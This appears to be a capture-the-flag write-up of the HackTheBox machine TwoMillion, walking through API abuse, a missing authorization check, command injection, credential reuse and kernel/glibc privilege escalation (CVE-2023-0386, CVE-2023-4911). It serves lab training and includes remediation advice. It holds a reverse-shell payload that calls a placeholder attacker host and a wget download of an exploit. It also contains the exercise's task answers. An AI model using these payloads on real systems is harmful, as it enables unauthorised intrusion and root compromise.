# HackTheBox — TwoMillion Write-Up
![](images/1.png)
**Platform:** HackTheBox  
**Machine:** TwoMillion  
**Difficulty:** Easy  
**Operating System:** Ubuntu 22.04.2 LTS  
**Kernel:** Linux 5.15.70

---

## 1. Machine Overview

TwoMillion is an Easy-rated Linux machine released by HackTheBox to celebrate the platform reaching two million registered users.

The machine recreates an older version of the HackTheBox website, including its original invitation-based registration system. By examining the client-side JavaScript, we can discover how the invitation mechanism works and generate a valid invitation code.

After creating an account, we enumerate the application's API endpoints and discover an authorization vulnerability that allows a regular user to promote their account to administrator.

Administrator access exposes another vulnerability in the VPN configuration generation functionality, where insufficient input validation leads to command injection. This provides an initial shell as `www-data`.

Further enumeration reveals database credentials stored in the application's `.env` file. Password reuse allows us to access the local `admin` account.

Finally, the outdated Linux kernel is vulnerable to CVE-2023-0386, which can be exploited to obtain root privileges.

## 2. Reconnaissance

### 2.1 Initial Port Scanning

We begin by scanning the target to identify accessible ports and running services.

**Attacker machine:**

```bash
iamwhoiam@iamwhoiam:~$ nmap -sC -sV -Pn <TARGET_IP>
```

**Scan results:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
80/tcp open  http    nginx

|_http-title: Did not follow redirect to http://2million.htb/
```

The scan identifies two accessible services:

- Port 22: SSH
- Port 80: HTTP

The web server redirects requests to `2million.htb`. We therefore need to configure local hostname resolution before continuing.

```bash
iamwhoiam@iamwhoiam:~$ echo '<TARGET_IP> 2million.htb' | sudo tee -a /etc/hosts
```

We can now access the website using its hostname.

### 2.2 HTTP Enumeration

Next, we perform another scan against the hostname to collect additional HTTP information.

```bash
iamwhoiam@iamwhoiam:~$ nmap -sC -sV 2million.htb
```

One interesting observation is that the application uses a `PHPSESSID` session cookie without the `HttpOnly` attribute.

This could increase the impact of a potential cross-site scripting vulnerability because JavaScript may be able to access the session cookie.

However, this finding alone does not establish that session hijacking is possible.

### 2.3 Directory Enumeration

We use Dirsearch to discover additional application paths.

```bash
iamwhoiam@iamwhoiam:~$ dirsearch -u http://2million.htb
```

Some interesting results include:

```text
/api             401
/api/v1          401
/login           200
/register        200
/home            302
/logout          302
/controllers/    403
/assets/         403
/views/          301
```

The `/api` and `/api/v1` directories return HTTP 401, indicating that these endpoints exist but require authentication.

The registration and login pages are accessible without an account.

The registration page also requires an invitation code.

While examining the website, we notice that it loads a JavaScript file named:

```text
/js/inviteapi.min.js
```

This file becomes our next point of investigation.

---

## 3. Initial Foothold

### 3.1 Examining the Invitation JavaScript

We inspect `inviteapi.min.js` to understand how the invitation system works.

The JavaScript contains an obfuscated expression generated using a common JavaScript packing technique.

Rather than manually examining the compressed code, we can submit it to a JavaScript beautifier and unpack the contents.

After deobfuscation, two important functions become visible:

**verifyInviteCode(code)**

This function sends a POST request to:

```text
/api/v1/invite/verify
```

It checks whether a supplied invitation code is valid.

**makeInviteCode()**

This function communicates with:

```text
/api/v1/invite/how/to/generate
```

It provides instructions for obtaining an invitation code.

The important discovery is that the invitation mechanism can be investigated directly through the API without having an existing account.

### 3.2 Obtaining Invitation Instructions

We send a POST request to the instruction endpoint.

**Attacker machine:**

```bash
iamwhoiam@iamwhoiam:~$ curl -X POST http://2million.htb/api/v1/invite/how/to/generate | jq .
```

The server responds with:

```json
{
  "0": 200,
  "success": 1,
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  },
  "hint": "Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."
}
```

The response indicates that ROT13 encoding is being used.

After decoding the message, we obtain the following instruction:

```text
In order to generate the invite code, make a POST request to /api/v1/invite/generate
```

This reveals the endpoint responsible for generating invitation codes.

### 3.3 Generating the Invitation Code

We now request a new invitation code.

```bash
iamwhoiam@iamwhoiam:~$ curl -X POST http://2million.htb/api/v1/invite/generate | jq .
```

The response contains an encoded invitation value:

```json
{
  "0": 200,
  "success": 1,
  "data": {
    "code": "WlcyVFMtVFBaMEgtOTBCVUEtNVlLUEc=",
    "format": "encoded"
  }
}
```

The value is Base64 encoded. We decode it using:

```bash
iamwhoiam@iamwhoiam:~$ echo 'WlcyVFMtVFBaMEgtOTBCVUEtNVlLUEc=' | base64 -d
```

The resulting invitation code is:

```text
ZW2TS-TPZ0H-90BUA-5YKPG
```

**Note:** The invitation code is session-specific and may change after resetting the machine.

### 3.4 Account Registration

With a valid invitation code, we can complete the registration process.

We create an account through the registration page and then authenticate using the newly created credentials.

After successful login, we gain access to the old HackTheBox dashboard.

This gives us an authenticated session that can be used to investigate the application's API functionality.

---

## 4. API Enumeration

### 4.1 Discovering API Endpoints

While examining the dashboard, we investigate the Connection Pack functionality.

Intercepting the VPN configuration download request in Burp Suite reveals the following endpoint:

```text
/api/v1/user/vpn/generate
```

This suggests that the application contains additional API functionality.

We then request the API root using our authenticated session cookie.

```bash
iamwhoiam@iamwhoiam:~$ curl -s http://2million.htb/api/v1 \
-H 'Cookie: PHPSESSID=<SESSION_ID>' | jq .
```

The application returns a route map containing several user and administrator endpoints.

**User endpoints:**

```text
GET  /api/v1
GET  /api/v1/invite/how/to/generate
GET  /api/v1/invite/generate
GET  /api/v1/invite/verify
GET  /api/v1/user/auth
GET  /api/v1/user/vpn/generate
GET  /api/v1/user/vpn/regenerate
GET  /api/v1/user/vpn/download

POST /api/v1/user/register
POST /api/v1/user/login
```

**Administrator endpoints:**

```text
GET  /api/v1/admin/auth

POST /api/v1/admin/vpn/generate

PUT  /api/v1/admin/settings/update
```

The interesting part is that administrator-related routes are disclosed even though our account does not have administrative privileges.

### 4.2 Checking Account Privileges

Before attempting to access administrator functionality, we check our current account status.

```bash
iamwhoiam@iamwhoiam:~$ curl -s http://2million.htb/api/v1/user/auth \
-H 'Cookie: PHPSESSID=<SESSION_ID>' | jq .
```

The response indicates that our account is authenticated but does not have administrator privileges.

The `is_admin` value is currently:

```json
"is_admin": 0
```

We now need to investigate whether the application has any weaknesses in its account privilege management.

### 4.3 Testing Mass Assignment

One possible attack is mass assignment.

This occurs when an application accepts user-controlled fields and automatically maps them to internal object properties without properly restricting which fields can be modified.

We test this possibility by adding an `is_admin` field to the registration request.

However, the application ignores the additional field and creates a normal account.

Therefore, registration does not provide a straightforward privilege escalation path.

We move on to the administrator settings endpoint.

---

## 5. Privilege Escalation Through API Authorization

### 5.1 Investigating the Settings Endpoint

The API route map identifies the following endpoint:

```text
PUT /api/v1/admin/settings/update
```

We investigate its expected request format by sending incomplete requests and observing the server responses.

Initially, the application reports:

```text
Invalid content type
```

This tells us that the endpoint expects JSON data.

After specifying the appropriate content type, the application reports missing parameters.

The two required fields are:

```text
email
is_admin
```

This suggests that the endpoint allows account settings, including the administrator privilege field, to be updated.

### 5.2 Exploiting the Missing Authorization Check

We submit a request containing both parameters.

```bash
iamwhoiam@iamwhoiam:~$ curl -s -X PUT http://2million.htb/api/v1/admin/settings/update \
-H 'Cookie: PHPSESSID=<SESSION_ID>' \
-H 'Content-Type: application/json' \
-d '{"email":"jhaxx@2million.htb","is_admin":1}' | jq .
```

The application responds:

```json
{
  "id": 13,
  "username": "jhaxx",
  "is_admin": 1
}
```

Our account now has administrator privileges.

The underlying problem is a missing server-side authorization check.

Although the endpoint is intended for administrators, it does not verify whether the currently authenticated user already has the required privileges before processing the update.

This is an authorization vulnerability that allows a regular authenticated user to modify their own privilege level.

We can confirm the change by checking the account authentication endpoint again.

---

## 6. Command Injection — Initial Shell

### 6.1 Investigating VPN Generation

After obtaining administrator privileges, we examine the endpoint responsible for generating VPN configurations:

```text
POST /api/v1/admin/vpn/generate
```

The endpoint accepts a username parameter and uses it while generating a VPN configuration.

This functionality deserves attention because user-controlled input may be passed to an operating system command.

We test the parameter using a harmless command substitution.

The following request is sent through Burp Suite:

```http
POST /api/v1/admin/vpn/generate HTTP/1.1
Host: 2million.htb
Cookie: PHPSESSID=<SESSION_ID>
Content-Type: application/json

{"username":"test$(whoami)"}
```

The response contains:

```text
Subject: C=GB, ST=London, L=London, O=testwww-data, CN=testwww-data
```

The output reveals that the supplied value is being processed by a shell command.

The `whoami` output appears in the generated certificate information.

This confirms that the username parameter is vulnerable to command injection.

### 6.2 Obtaining a Reverse Shell

We can use the same injection point to execute a reverse shell command.

First, start a listener on the attacking machine.

**Attacker machine — Terminal 1:**

```bash
iamwhoiam@iamwhoiam:~$ nc -lvnp 4444
```

Next, submit the following request through Burp Suite, replacing `<ATTACKER_IP>` with the VPN IP address of the attacking machine.

**HTTP request:**

```http
POST /api/v1/admin/vpn/generate HTTP/1.1
Host: 2million.htb
Cookie: PHPSESSID=<SESSION_ID>
Content-Type: application/json

{"username":"test$(bash -c 'exec bash -i &>/dev/tcp/<ATTACKER_IP>/4444 <&1')"}
```

The listener receives an incoming connection.

```text
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 42740
```

We now have a shell running under the web server account.

```text
www-data@2million:~/html$
```

The initial foothold is successful.

---

## 7. Lateral Movement — www-data to admin

### 7.1 Searching for Application Credentials

With access to the target system, we begin examining the application directory.

One interesting file is `.env`, which commonly stores application configuration values, including database connection details.

We inspect it:

```bash
www-data@2million:~/html$ cat /var/www/html/.env
```

The file contains:

```text
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=<PASSWORD_REDACTED>
```

We have discovered database credentials.

An important observation is that the database username is `admin`. We can test whether the password has also been reused for the Linux account with the same username.

### 7.2 Switching to the admin Account

We attempt to authenticate as the local `admin` user.

```bash
www-data@2million:~/html$ su admin
```

After supplying the recovered password, authentication succeeds.

For a more stable session, we establish an SSH connection.

**Attacker machine:**

```bash
iamwhoiam@iamwhoiam:~$ ssh admin@2million.htb
```

We successfully access the account.

```text
Welcome to Ubuntu 22.04.2 LTS
Linux 5.15.70-051570-generic x86_64

admin@2million:~$
```

We have now moved from the low-privileged web server account to the local `admin` account.

### 7.3 Retrieving the User Flag

We locate the user flag in the admin home directory.

```bash
admin@2million:~$ cat /home/admin/user.txt
```

```text
<USER_FLAG_REDACTED>
```

The user-level objective is complete.

---

## 8. Further Enumeration

### 8.1 Checking Local Services

Before attempting privilege escalation, we enumerate locally running services.

```bash
admin@2million:~$ ss -tl
```

Among the listening services, we identify:

```text
127.0.0.1:mysql
127.0.0.1:11211
```

These indicate that MySQL/MariaDB and Memcached are listening on localhost.

Since we already recovered database credentials, we can investigate the database further.

### 8.2 Database Enumeration

We connect to the application's database using the credentials discovered in `.env`.

```bash
admin@2million:~$ mysql -u admin -p'<PASSWORD_REDACTED>' htb_prod
```

We then inspect the user table:

```sql
SELECT username, password, is_admin FROM users;
```

The database contains several user records, including:

```text
TRX
TheCyberGeek
jhaxx
MassAsssignment
```

The stored passwords are bcrypt hashes, identifiable by their `$2y$` prefix.

These hashes can be investigated offline using Hashcat mode `3200`.

However, password cracking does not produce a useful result in this attempt, so we continue with operating system enumeration.

---

## 9. Privilege Escalation — Root

### 9.1 Investigating the Admin Mailbox

During local enumeration, we notice that the admin account has received an email.

We inspect the mailbox:

```bash
admin@2million:~$ cat /var/mail/admin
```

The message contains an important warning from another administrator.

**Email subject:**

```text
Urgent: Patch System OS
```

The message discusses the need to update the operating system and specifically mentions a serious vulnerability involving OverlayFS and FUSE.

This gives us a strong indication of the privilege escalation path.

### 9.2 Checking the Kernel Version

We inspect the currently running kernel.

```bash
admin@2million:~$ uname -a
```

Output:

```text
Linux 2million 5.15.70-051570-generic
#202209231339 SMP Fri Sep 23 13:45:37 UTC 2022 x86_64
```

The kernel is outdated.

The email's reference to OverlayFS and FUSE points towards **CVE-2023-0386**.

### 9.3 Understanding CVE-2023-0386

CVE-2023-0386 is a Linux kernel vulnerability involving OverlayFS and FUSE.

The issue is related to how OverlayFS handles files copied from a lower filesystem layer into an upper layer.

Under vulnerable conditions, the kernel does not correctly handle certain file ownership and permission attributes during the copy-up operation.

An unprivileged local user can abuse this behavior to obtain a SUID executable with root ownership and ultimately execute commands with root privileges.

The target's old kernel makes this vulnerability worth investigating.

### 9.4 Preparing the Exploit

We obtain a public proof-of-concept implementation.

**Attacker machine:**

```bash
iamwhoiam@iamwhoiam:~$ git clone https://github.com/sxlmnwb/CVE-2023-0386
iamwhoiam@iamwhoiam:~$ cd CVE-2023-0386
iamwhoiam@iamwhoiam:~/CVE-2023-0386$ make all
```

After compiling the required files, we package the directory for transfer.

```bash
iamwhoiam@iamwhoiam:~/CVE-2023-0386$ cd ..
iamwhoiam@iamwhoiam:~$ tar -cjvf CVE-2023-0386.tar.bz2 CVE-2023-0386
```

We start a temporary HTTP server:

```bash
iamwhoiam@iamwhoiam:~$ python3 -m http.server 80
```

### 9.5 Transferring the Exploit to the Target

On the compromised machine, we download the archive.

```bash
admin@2million:~$ cd /tmp
admin@2million:/tmp$ wget http://<ATTACKER_IP>/CVE-2023-0386.tar.bz2
```

Extract the archive:

```bash
admin@2million:/tmp$ tar -xjvf CVE-2023-0386.tar.bz2
admin@2million:/tmp$ cd CVE-2023-0386
```

The exploit requires two processes running simultaneously.

### 9.6 Executing the Exploit

We open two terminal sessions to the target.

**Terminal 1:**

```bash
admin@2million:/tmp/CVE-2023-0386$ ./fuse ./ovlcap/lower ./gc
```

The process starts the FUSE filesystem and waits for the second part of the exploit.

**Terminal 2:**

```bash
admin@2million:/tmp/CVE-2023-0386$ ./exp
```

The exploit performs the OverlayFS copy-up operation.

The output indicates that the operation has succeeded and a SUID executable has been created with root ownership.

```text
uid:33 gid:33
[+] mount success

-rwsrwxrwx 1 nobody nogroup 16112 Jan 1 1970 file

[+] exploit success!
```

The exploit has successfully completed its privilege escalation operation.

### 9.7 Obtaining Root Access

We now execute the generated SUID executable to obtain a root shell.

```bash
admin@2million:/tmp/CVE-2023-0386$ ./gc
```

We verify our privileges:

```bash
root@2million:/tmp$ whoami
root
```

The output confirms that we have successfully obtained root access.

Finally, we retrieve the root flag:

```bash
root@2million:/tmp$ cat /root/root.txt
```

```text
<ROOT_FLAG_REDACTED>
```

<badge>Root access obtained</badge>

---

## 10. Alternative Privilege Escalation — CVE-2023-4911

Another interesting vulnerability worth investigating on this machine is **CVE-2023-4911**, commonly known as Looney Tunables.

This vulnerability affects the GNU C Library (glibc), specifically the dynamic loader `ld.so`.

It is caused by a buffer overflow triggered by specially crafted `GLIBC_TUNABLES` environment variables.

### 10.1 Checking the glibc Version

We first identify the installed glibc version.

```bash
admin@2million:~$ ldd --version
```

Output:

```text
ldd (Ubuntu GLIBC 2.35-0ubuntu3.1) 2.35
```

The installed version is old enough to warrant further vulnerability investigation.

### 10.2 Testing the Vulnerability

We can perform a preliminary test using the following command:

```bash
admin@2million:~$ env -i \
"GLIBC_TUNABLES=glibc.malloc.mxfast=glibc.malloc.mxfast=A" \
"Z=$(printf '%08192x' 1)" /usr/bin/su --help
```

The observed output is:

```text
Segmentation fault (core dumped)
```

This indicates that the malformed environment variable triggers a crash. A crash alone is not definitive proof of successful exploitability, but it provides a useful indication for further investigation.

### 10.3 Running the Proof of Concept

A public proof-of-concept implementation can be used to investigate the vulnerability.

```bash
admin@2million:~$ python3 gnu-acme.py
```

The exploit output includes information about the system's libc, dynamic loader, and the attempted exploitation process.

After successful exploitation, we obtain a shell.

We verify the current privileges:

```bash
root@2million:~$ id
```

Output:

```text
uid=0(root) gid=1000(admin) groups=1000(admin)
```
Task 1

Hint
How many TCP ports are open?

2

Submit Task
Task 2

Hint
What is the name of the JavaScript file loaded by the /invite page that has to do with invite codes?

inviteapi.min.js

Submit Task
Task 3

Hint
What JavaScript function on the invite page returns the first hint about how to get an invite code? Don't include () in the answer.

makeInviteCode

Submit Task
Task 4

Hint
The endpoint in makeInviteCode returns encrypted data. That message provides another endpoint to query. That endpoint returns a code value that is encoded with what very common binary to text encoding format. What is the name of that encoding?

base64

Submit Task
Task 5

Hint
What is the path to the endpoint the page uses when a user clicks on "Connection Pack"?

/api/v1/user/vpn/generate

Submit Task
Task 6

Hint
How many API endpoints are there under /api/v1/admin?

3

Submit Task
Task 7

Hint
What API endpoint can change a user account to an admin account?

/api/v1/admin/settings/update

Submit Task
Task 8

Hint
What API endpoint has a command injection vulnerability in it?

/api/v1/admin/vpn/generate

Submit Task
Task 9
Submit User Flag
Submit the flag located in the admin user's home directory.

User flag owned

Submit Flag

Submit Rating
Task 11

Hint
What is the email address of the sender of the email sent to admin?

ch4p@2million.htb

Submit Task
Task 12

Hint
What is the 2023 CVE ID for a vulnerability in that allows an attacker to move files in the Overlay file system while maintaining metadata like the owner and SetUID bits?

CVE-2023-0386

Submit Task
Submit Root Flag
Submit the flag located in root's home directory.

Root flag owned

Submit Flag

Submit Rating
Task 14

Hint
[Alternative Priv Esc] What is the version of the GLIBC library on TwoMillion?

2.35

Submit Task
Task 15

Hint
[Alternative Priv Esc] What is the CVE ID for the 2023 buffer overflow vulnerability in the GNU C dynamic loader?

CVE-2023-4911

Submit Task
Task 16

Hint
[Alternative Priv Esc] With a shell as admin or www-data, find a POC for Looney Tunables. What is the name of the environment variable that triggers the buffer overflow? After answering this question, run the POC and get a shell as root.

GLIBC_TUNABLES


![](images/2.png)
This demonstrates another potential privilege escalation path.

**Note:** CVE-2023-4911 is an alternative investigation path. The OverlayFS/FUSE vulnerability is the path directly indicated by the administrator's email.

---

## 11. Remediation

The vulnerabilities identified during this assessment can be addressed through the following security improvements.

### 11.1 Invitation API Exposure

The invitation-generation API should not be unnecessarily accessible to unauthenticated users.

Implement server-side authorization, appropriate rate limiting, and abuse prevention controls.

Client-side JavaScript obfuscation should never be considered a security mechanism.

### 11.2 API Information Disclosure

The application should avoid exposing sensitive administrator functionality to ordinary users.

API documentation and route enumeration should be restricted where appropriate.

### 11.3 Missing Authorization Check

The settings update endpoint must verify the privileges of the requesting user before allowing sensitive account modifications.

Users should never be able to grant themselves administrator privileges by modifying request parameters.

### 11.4 Command Injection

The VPN generation functionality must properly handle user-supplied input.

Avoid constructing shell commands through string concatenation.

Use safe process execution methods with separately supplied arguments and enforce strict input validation.

### 11.5 Credential Exposure

Sensitive application configuration files should not be accessible through the web root.

Database passwords should be stored securely, and credentials should not be reused between database accounts and operating system accounts.

Any exposed credentials should be rotated immediately.

### 11.6 Outdated Linux Kernel

The operating system should receive regular security updates.

The kernel and glibc should be upgraded to supported patched versions.

Where appropriate, additional restrictions on unprivileged user namespaces can reduce exposure while updates are being deployed.

---

## 12. Conclusion

TwoMillion demonstrates how multiple relatively small security weaknesses can combine to compromise an entire Linux system.

The attack begins with an exposed invitation-generation mechanism and continues through API enumeration. A missing authorization check allows administrator privilege escalation, while unsafe input handling in the VPN generation endpoint provides command execution as `www-data`.

Credential reuse then allows access to the local `admin` account. Finally, an outdated Linux kernel exposes the system to CVE-2023-0386, allowing the transition from an ordinary user to root.

**Key vulnerabilities and concepts covered:**

- JavaScript deobfuscation
- ROT13 and Base64 decoding
- API enumeration
- Mass assignment testing
- Broken authorization / IDOR
- Command injection
- Reverse shell establishment
- Credential discovery and password reuse
- MySQL enumeration
- CVE-2023-0386 — OverlayFS/FUSE privilege escalation
- CVE-2023-4911 — Looney Tunables

**Disclaimer:** This write-up is intended for educational purposes and authorized penetration-testing environments such as HackTheBox. Do not attempt these techniques against systems without explicit permission.
